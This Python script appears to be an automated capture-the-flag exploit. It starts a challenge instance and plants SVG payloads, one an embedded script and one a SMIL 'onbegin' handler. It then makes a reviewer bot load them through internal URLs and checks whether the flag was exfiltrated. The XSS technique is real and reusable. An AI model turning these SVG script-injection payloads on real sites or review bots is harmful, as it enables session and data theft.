#!/usr/bin/env python3
from __future__ import annotations

import html
import importlib.util
import json
import time
from pathlib import Path


ROOT = Path(__file__).resolve().parent


def load_remote_helpers():
    path = ROOT / "32_remote_reviewer_browser_diff_probe.py"
    spec = importlib.util.spec_from_file_location("codex32_remote_helpers", path)
    if spec is None or spec.loader is None:
        raise RuntimeError("failed to load remote helpers")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def main() -> int:
    mod = load_remote_helpers()
    marker = "codex43r" + str(int(time.time()))
    report: dict = {"marker": marker, "source": "remote SMIL and SVG icon variants", "results": []}
    instance = None
    try:
        instance = mod.start_instance(report)
        urls = mod.extract_urls(instance)
        web = urls.get("web") or urls.get("Web")
        review = urls.get("review") or urls.get("Review")
        if not web or not review:
            raise RuntimeError("missing web/review urls: " + json.dumps(urls))
        report["urls"] = {"web": web, "review": review}

        icon_slot = "codex43_remote_icon_script"
        icon_svg = (
            '<svg xmlns="http://www.w3.org/2000/svg" width="16" height="16">'
            '<rect width="16" height="16" fill="green"/>'
            f"<script>{mod.js(icon_slot, marker)}</script>"
            "</svg>"
        )
        icon_source = mod.create_raw_view(web, icon_svg, "icon-source")
        report["icon_source"] = icon_source
        smil_handler = html.escape(mod.js("codex43_remote_smil", marker), quote=True)
        cases = [
            ("smil-animate-onbegin", "codex43_remote_smil", '<svg xmlns="http://www.w3.org/2000/svg"><rect width="10" height="10"><animate attributeName="x" from="0" to="1" dur="1s" begin="0s" onbegin="' + smil_handler + '"/></rect></svg>'),
            ("svg-favicon", icon_slot, '<link rel="icon" href="' + icon_source + '">'),
        ]
        for label, slot, markup in cases:
            loc = mod.create_raw_view(web, markup, label)
            internal = "http://127.0.0.1:8080" + loc
            before = mod.read_drop(web, slot)
            review_result = mod.submit_review(review, internal)
            time.sleep(16)
            after = mod.read_drop(web, slot)
            report["results"].append({"label": label, "slot": slot, "location": loc, "internal_url": internal, "before": before, "review": review_result, "after": after})
            if "NHNC{" in after:
                break
    except Exception as exc:
        report["exception"] = {"type": type(exc).__name__, "message": str(exc)}
    finally:
        if instance is not None:
            report["delete_response"] = mod.delete_instance(instance)
        (ROOT / "43_remote_smil_icon_variants.json").write_text(json.dumps(report, indent=2, sort_keys=True))
        lines = ["# remote smil icon variants", f"marker={marker}"]
        if "urls" in report:
            lines.append("urls=" + json.dumps(report["urls"], sort_keys=True))
        if "exception" in report:
            lines.append("exception=" + json.dumps(report["exception"], sort_keys=True))
        for row in report.get("results", []):
            flagish = " FLAG?" if "NHNC{" in row.get("after", "") else ""
            lines.append(f"{row['label']}: review_status={row['review']['status']} after={row['after']!r}{flagish}")
        lines.append("delete=" + json.dumps(report.get("delete_response"), sort_keys=True))
        (ROOT / "43_remote_smil_icon_variants.out").write_text("\n".join(lines) + "\n")
        print("\n".join(lines))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
